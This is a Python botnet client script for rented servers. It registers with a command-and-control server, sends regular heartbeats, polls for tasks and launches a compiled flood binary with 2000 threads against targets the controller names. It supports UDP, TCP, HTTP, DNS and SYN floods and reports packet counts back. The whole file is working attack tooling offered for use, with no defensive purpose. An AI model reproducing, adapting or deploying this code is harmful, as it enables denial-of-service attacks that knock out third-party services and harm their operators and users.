#!/usr/bin/env python3
# bot_client.py – For each VPS (with report)
import requests
import subprocess
import socket
import time
import os
import threading

C2_SERVER = "http://YOUR_API_IP:5000"   # 🔥 CHANGE THIS
BOT_ID = socket.gethostname() + "_" + str(os.getpid())
BINARY_PATH = "./attack_binary"

def get_bandwidth():
    # Change according to your VPS actual bandwidth (Mbps)
    return 1000  # 1 Gbps

def register():
    try:
        ip = requests.get("https://api.ipify.org", timeout=5).text
    except:
        ip = "unknown"
    bandwidth = get_bandwidth()
    resp = requests.post(f"{C2_SERVER}/api/bot/register", json={
        "bot_id": BOT_ID, "ip": ip, "bandwidth": bandwidth
    }, timeout=10)
    return resp.status_code == 200

def heartbeat_loop():
    while True:
        try:
            requests.post(f"{C2_SERVER}/api/bot/heartbeat", json={"bot_id": BOT_ID}, timeout=5)
        except:
            pass
        time.sleep(30)

def attack_task(attack_id, target, port, duration, method, payload_type):
    method_map = {"udp":1, "tcp":2, "http":3, "dns":4, "syn":5}
    m = method_map.get(method, 1)
    payload_map = {"garbage":1, "http":2, "dns":3, "tcp_syn":4, "icmp":5}
    p = payload_map.get(payload_type, 1)
    cmd = [BINARY_PATH, target, str(port), str(duration), "2000", str(m), str(p)]  # 2000 threads
    try:
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=duration+5)
        packets = 0
        for line in proc.stdout.split('\n'):
            if 'Total packets:' in line:
                packets = int(line.split(':')[1].strip())
        # Report back to C2
        requests.post(f"{C2_SERVER}/api/bot/report", json={
            "bot_id": BOT_ID, "attack_id": attack_id, "packets": packets
        }, timeout=5)
    except Exception as e:
        print(f"Attack error: {e}")

def main_loop():
    while True:
        try:
            resp = requests.post(f"{C2_SERVER}/api/bot/get_task", json={"bot_id": BOT_ID}, timeout=10)
            if resp.status_code == 200:
                task = resp.json()
                if task.get('task') == 'attack':
                    t = threading.Thread(target=attack_task, args=(
                        task['attack_id'], task['target'], task['port'],
                        task['duration'], task.get('method','udp'), task.get('payload','garbage')
                    ))
                    t.start()
        except Exception as e:
            print(f"Main loop error: {e}")
        time.sleep(5)

if __name__ == "__main__":
    if not os.path.exists(BINARY_PATH):
        print("[-] Binary not found. Compile attack_binary.c and place it.")
        exit(1)
    if register():
        threading.Thread(target=heartbeat_loop, daemon=True).start()
        main_loop()
    else:
        print("[-] Registration failed")